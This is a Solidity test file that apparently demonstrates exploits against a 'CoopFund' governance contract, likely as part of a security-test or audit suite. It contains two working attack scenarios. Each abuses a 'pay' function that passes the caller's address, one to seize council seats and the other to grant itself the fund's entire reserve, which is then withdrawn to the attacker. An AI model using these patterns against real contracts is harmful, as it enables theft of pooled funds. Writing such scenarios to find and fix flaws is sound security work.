// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Scenario} from "./Scenario.sol";
import {CoopFund} from "../src/CoopFund.sol";

/// Takes two seats on the council, then grants itself the reserve by an ordinary motion.
contract TakesTheCouncil is Scenario {
    function exploit() internal override {
        // `pay` passes the payer's address, so each helper appoints itself.
        Seat first = new Seat();
        Seat second = new Seat();
        first.sit(fund, 0);
        second.sit(fund, 1);

        uint256 all = fund.reserve();
        uint256 id = first.propose(fund, abi.encodeCall(CoopFund.grant, (attacker, all)));
        second.approve(fund, id);
        fund.withdraw(all);
    }
}

contract Seat {
    function sit(CoopFund fund, uint256 seat) external {
        fund.pay(address(fund), 0, CoopFund.appoint.selector, seat);
    }

    function propose(CoopFund fund, bytes calldata action) external returns (uint256 id) {
        id = fund.propose(action);
        fund.approve(id);
    }

    function approve(CoopFund fund, uint256 id) external {
        fund.approve(id);
    }
}

/// The same grant, asked for by a contract of its own, which is then paid out to the attacker.
contract ThroughAContract is Scenario {
    function exploit() internal override {
        Asker asker = new Asker();
        asker.take(fund, attacker);
    }
}

contract Asker {
    function take(CoopFund fund, address to) external {
        uint256 all = fund.reserve();
        fund.pay(address(fund), 0, CoopFund.grant.selector, all);
        fund.withdraw(all);
        payable(to).transfer(address(this).balance);
    }

    receive() external payable {}
}
